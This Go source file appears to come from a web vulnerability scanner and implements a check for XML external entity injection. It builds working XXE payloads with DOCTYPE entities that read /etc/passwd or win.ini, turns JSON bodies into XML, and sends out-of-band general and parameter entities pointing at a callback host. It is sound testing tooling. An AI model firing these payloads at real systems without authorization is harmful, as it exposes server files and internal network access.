// Package xxe detects XML external entity (XXE) injection.
package xxe

import (
	"bytes"
	"context"
	"encoding/json"
	"encoding/xml"
	"errors"
	"html"
	"io"
	"net/http"
	"regexp"
	"sort"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Check{}) }

const rule = "inject.xxe"

// entity is the external entity's name in every payload.
const entity = "ywxxe"

type file struct {
	os, uri, name string
	re            *regexp.Regexp
}

var files = []file{
	{"unix", "file:///etc/passwd", "/etc/passwd", regexp.MustCompile(`root:[^:\n]*:0:0:`)},
	{"windows", "file:///c:/windows/win.ini", `C:\Windows\win.ini`, inject.WinINI},
}

// Check tests requests with XML bodies for XML external entities: it adds a
// DOCTYPE declaring an entity that reads a system file (/etc/passwd,
// win.ini) and puts the entity in an element's text; the file's content in
// the response is the finding. Requests with JSON bodies are also sent as
// XML with the same entity, since some frameworks parse either, and
// parameters whose value is an XML document get the same document (Solr's
// XML query parser, CVE-2017-12629). XML bodies are also sent as an XOP
// package (MTOM) whose element includes the file (xop.go): SOAP stacks
// that refuse a DOCTYPE fetch an include. Each request shape (and each
// such parameter) is tested once.
type Check struct{}

func (Check) Meta() engine.Meta {
	return engine.Meta{
		ID:   "inject.xxe",
		Name: "XML external entities",
		Description: "Sends XML bodies (JSON bodies converted to XML, and parameters that hold XML documents) with " +
			"an external entity that reads a system file, and XML bodies as MTOM with an XOP include of it, and reports " +
			"requests whose responses contain the file (or, with --oob, whose parser fetches the entity).",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates:     []engine.Escalation{engine.FormsEscalation, {Level: engine.Intrusive, Adds: "XML files uploaded where the site takes uploads."}},
		Tags:          []string{"injection", "xxe", "xml"},
		Rules:         []string{rule},
	}
}

func (Check) Run(ctx context.Context, env *engine.Env) error {
	var targets []file
	profile := stack.Of(env)
	for _, f := range files {
		if ex, _ := profile.Excludes(stack.OS, f.os); !ex {
			targets = append(targets, f)
		}
	}
	done := map[string]bool{}
	for ctx, p := range facts.EachPoint(ctx, env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		c, ok := carrierFor(p)
		if !ok || !env.AllowsPoint(p) {
			continue
		}
		shape := strings.ToUpper(p.Method) + " " + p.URL.Scheme + "://" + p.URL.Host + p.URL.Path
		if c.param {
			shape += " " + string(p.Location) + ":" + p.Name
		}
		if done[shape] {
			continue
		}
		done[shape] = true
		if f := test(ctx, env, c, targets); f != nil {
			env.Emit(*f)
			continue
		}
		if f := xop(ctx, env, c, targets); f != nil {
			env.Emit(*f)
			continue
		}
		// Out of band (--oob): a parser that resolves entities without
		// showing them or erring fetches the host.
		oobEntities(ctx, env, c)
	}
	// XML files uploaded, where uploads are taken (intrusive: a file is
	// sent).
	if env.Allows(engine.Intrusive) {
		for _, u := range uploads(env) {
			if err := ctx.Err(); err != nil {
				return err
			}
			if f := testUpload(ctx, env, u, targets); f != nil {
				env.Emit(*f)
			}
		}
	}
	return nil
}

// carrier is how a point carries a document: an XML body, a JSON body sent
// as XML instead, or a parameter whose value is an XML document (Solr's q
// with its XML query parser, SAML and SOAP in forms).
type carrier struct {
	p         inject.Point
	technique string                  // the finding's technique
	param     bool                    // the document is a parameter's value
	doc       func(uri string) string // the document with the entity; "" when it can't
}

// carrierFor reports how p carries a document, if it does.
func carrierFor(p inject.Point) (carrier, bool) {
	switch p.Location {
	case inject.LocXML:
		return carrier{p: p, technique: "xml-body", doc: func(uri string) string { return withEntity(p, uri) }}, true
	case inject.LocJSON:
		return carrier{p: p, technique: "content-type-switch", doc: func(uri string) string { return jsonAsXML(p, uri) }}, true
	}
	if root := xmlRoot(p.Value); root != "" {
		return carrier{p: p, technique: "xml-parameter", param: true, doc: func(uri string) string { return valueWithEntity(p.Value, root, uri) }}, true
	}
	return carrier{}, false
}

// send sends doc as the carrier carries it: the body, or the parameter's
// value.
func (c carrier) send(ctx context.Context, env *engine.Env, doc string) (*httpx.Exchange, error) {
	if !c.param {
		return send(ctx, env, c.p, doc)
	}
	req, err := c.p.Build(ctx, doc, inject.Replace)
	if err != nil {
		return nil, err
	}
	return env.HTTP.Do(req)
}

func (c carrier) location() finding.Location {
	return finding.Location{URL: c.p.URL.String(), Method: c.p.Method, Parameter: c.p.Name, ParameterIn: string(c.p.Location)}
}

// xmlRoot returns the root element's name (with any prefix, as written)
// of a value that is an XML document: markup from its first character, one
// element and nothing after it but space and comments, no DOCTYPE of its
// own. Otherwise "".
func xmlRoot(v string) string {
	t := strings.TrimSpace(v)
	if !strings.HasPrefix(t, "<") || strings.Contains(t, "<!DOCTYPE") || len(t) > 64<<10 {
		return ""
	}
	d := xml.NewDecoder(strings.NewReader(t))
	root, depth, done := "", 0, false
	for {
		tok, err := d.Token()
		if errors.Is(err, io.EOF) {
			if done {
				return root
			}
			return ""
		}
		if err != nil {
			return ""
		}
		switch x := tok.(type) {
		case xml.StartElement:
			if done {
				return "" // a second element
			}
			if depth == 0 {
				root = x.Name.Local
				// The prefix as written, not the namespace's URL.
				off := int(d.InputOffset())
				if m := rootName.FindStringSubmatch(t[:off]); m != nil {
					root = m[1]
				}
			}
			depth++
		case xml.EndElement:
			depth--
			if depth == 0 {
				done = true
			}
		case xml.CharData:
			if depth == 0 && strings.TrimSpace(string(x)) != "" {
				return "" // text outside the element
			}
		case xml.Directive:
			return ""
		}
	}
}

// rootName is the name of the last start tag in a document's beginning.
var rootName = regexp.MustCompile(`<([\w.:-]+)[^<]*$`)

// valueWithEntity returns a parameter's XML document with a DOCTYPE
// declaring the entity (after any XML declaration) and the entity in its
// first leaf's text, or, with no leaf, in the root element.
func valueWithEntity(v, root, uri string) string {
	doc := strings.TrimSpace(v)
	ref := "&" + entity + ";"
	if leaves, err := inject.XMLLeaves([]byte(doc)); err == nil && len(leaves) > 0 {
		sp := leaves[0].Span
		doc = doc[:sp[0]] + ref + doc[sp[1]:]
	} else if i := strings.Index(doc, "<"+root); i >= 0 {
		// <root/> becomes <root>&ent;</root>; <root a="b"/> the same.
		end := strings.IndexByte(doc[i:], '>')
		if end < 0 {
			return ""
		}
		end += i
		if doc[end-1] == '/' {
			doc = doc[:end-1] + ">" + ref + "</" + root + ">" + doc[end+1:]
		} else {
			doc = doc[:end+1] + ref + doc[end+1:]
		}
	}
	at := 0
	if strings.HasPrefix(doc, "<?xml") {
		at = strings.Index(doc, "?>") + 2
	}
	return doc[:at] + doctype(root, uri) + doc[at:]
}

func test(ctx context.Context, env *engine.Env, c carrier, targets []file) *finding.Finding {
	p := c.p
	req, err := p.Baseline(ctx)
	if err != nil {
		return nil
	}
	base, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	for _, t := range targets {
		if t.re.Match(base.Body) {
			continue
		}
		body, technique := c.doc(t.uri), c.technique
		if body == "" {
			continue
		}
		ex, err := c.send(ctx, env, body)
		if err != nil {
			continue
		}
		if m := t.re.Find(ex.Body); m != nil {
			ev := ex.Evidence()
			ev.Payload = body
			ev.Highlight = string(m)
			ev.Data = map[string]string{"technique": technique, "file": t.name}
			return &finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain, Location: c.location(), Evidence: ev}
		}
	}
	return errorBased(ctx, env, c)
}

// missingFile matches a parser's error for an external entity whose file
// doesn't exist, naming it ({f}): libxml2 (lxml, PHP), Java, .NET.
const missingFile = `(?:failed to load (?:external entity|"?file)[^\n]{0,40}{f}|{f}[^\n]{0,20}\(No such file or directory\)|` +
	`(?:FileNotFoundException|Could not find (?:file|a part of the path))[^\n]{0,80}{f})`

// errorBased declares an entity for a file that can't exist, named at
// random: an error naming it shows the parser tried to load it, even when
// the document's content is never shown.
func errorBased(ctx context.Context, env *engine.Env, c carrier) *finding.Finding {
	name := "yw" + strings.ToLower(inject.Letters(10))
	uri := "file:///" + name
	body, technique := c.doc(uri), c.technique+" error"
	if c.technique == "xml-body" {
		technique = "error"
	}
	if body == "" {
		return nil
	}
	ex, err := c.send(ctx, env, body)
	if err != nil {
		return nil
	}
	re := regexp.MustCompile(strings.ReplaceAll(missingFile, "{f}", regexp.QuoteMeta(name)))
	m := re.Find([]byte(html.UnescapeString(string(ex.Body))))
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = body
	ev.Highlight = string(m)
	ev.Data = map[string]string{"technique": technique, "file": "/" + name,
		"how": "the parser tried to load a file named in an external entity, and reported it missing"}
	return &finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain, Location: c.location(), Evidence: ev}
}

// send posts body as XML to the point's URL, with its headers.
func send(ctx context.Context, env *engine.Env, p inject.Point, body string) (*httpx.Exchange, error) {
	req, err := http.NewRequestWithContext(ctx, strings.ToUpper(p.Method), p.URL.String(), strings.NewReader(body))
	if err != nil {
		return nil, err
	}
	for k, vs := range p.Header {
		req.Header[http.CanonicalHeaderKey(k)] = append([]string(nil), vs...)
	}
	ct := p.XMLType
	if ct == "" {
		ct = "application/xml"
	}
	req.Header.Set("Content-Type", ct)
	return env.HTTP.Do(req)
}

func doctype(root, uri string) string {
	return `<!DOCTYPE ` + root + ` [<!ENTITY ` + entity + ` SYSTEM "` + uri + `">]>`
}

// withEntity returns the point's XML body with the entity in place of its
// element's text, and a DOCTYPE declaring it after any XML declaration.
// Documents that already have a DOCTYPE are left alone.
func withEntity(p inject.Point, uri string) string {
	doc := p.XML
	if bytes.Contains(doc, []byte("<!DOCTYPE")) || p.XMLSpan[1] > len(doc) {
		return ""
	}
	leaves, err := inject.XMLLeaves(doc)
	if err != nil || len(leaves) == 0 {
		return ""
	}
	body := string(doc[:p.XMLSpan[0]]) + "&" + entity + ";" + string(doc[p.XMLSpan[1]:])
	at := 0
	trimmed := strings.TrimLeft(body, "\ufeff \t\r\n")
	if strings.HasPrefix(trimmed, "<?xml") {
		at = len(body) - len(trimmed) + strings.Index(trimmed, "?>") + 2
	}
	return body[:at] + doctype(leaves[0].Root, uri) + body[at:]
}

// jsonAsXML converts the point's JSON body to XML under a root element,
// with the entity in place of the point's field.
func jsonAsXML(p inject.Point, uri string) string {
	var doc any
	dec := json.NewDecoder(bytes.NewReader(p.JSON))
	dec.UseNumber()
	if dec.Decode(&doc) != nil {
		return ""
	}
	var b strings.Builder
	b.WriteString(`<?xml version="1.0" encoding="UTF-8"?>` + doctype("root", uri))
	writeElement(&b, "root", doc, nil, p.JSONPath)
	return b.String()
}

func samePath(a, b []any) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

func writeElement(b *strings.Builder, name string, v any, path, target []any) {
	switch x := v.(type) {
	case map[string]any:
		keys := make([]string, 0, len(x))
		for k := range x {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		b.WriteString("<" + name + ">")
		for _, k := range keys {
			writeElement(b, k, x[k], append(append([]any{}, path...), k), target)
		}
		b.WriteString("</" + name + ">")
	case []any:
		for i, el := range x {
			writeElement(b, name, el, append(append([]any{}, path...), i), target)
		}
	default:
		b.WriteString("<" + name + ">")
		if samePath(path, target) {
			b.WriteString("&" + entity + ";")
		} else if x != nil {
			var esc bytes.Buffer
			_ = xml.EscapeText(&esc, []byte(strings.Trim(jsonString(x), `"`)))
			b.Write(esc.Bytes())
		}
		b.WriteString("</" + name + ">")
	}
}

func jsonString(v any) string {
	b, _ := json.Marshal(v)
	return string(b)
}

// oobEntities sends two documents naming out-of-band hosts: one with a
// general external entity in the point's element, one with an external
// parameter entity (a DTD fetched by parsers that load DTDs but don't
// expand entities in the document). Each is reported when the parser
// fetches or looks up its host. Without an out-of-band session, nothing is
// sent.
func oobEntities(ctx context.Context, env *engine.Env, c carrier) {
	for _, kind := range []string{"general entity", "parameter entity"} {
		sent := &inject.OOBProbe{}
		var body string
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			return finding.Finding{
				RuleID: rule, Confidence: inject.OOBConfidence(is), Location: c.location(),
				Evidence: inject.OOBEvidence(sent, body, is, map[string]string{"entity": kind, "body": c.technique}),
			}, true
		})
		if !ok {
			return
		}
		uri := "http://" + host + "/"
		body = c.doc(uri)
		if body == "" {
			return
		}
		if kind == "parameter entity" {
			// The general entity's declaration, as a parameter entity
			// referenced in the DTD itself.
			body = strings.Replace(body, `<!ENTITY `+entity+` SYSTEM "`+uri+`">]>`,
				`<!ENTITY % `+entity+` SYSTEM "`+uri+`"> %`+entity+`;]>`, 1)
			body = strings.Replace(body, "&"+entity+";", "", 1)
		}
		if ex, err := c.send(ctx, env, body); err == nil {
			sent.Sent(ex)
		}
	}
}
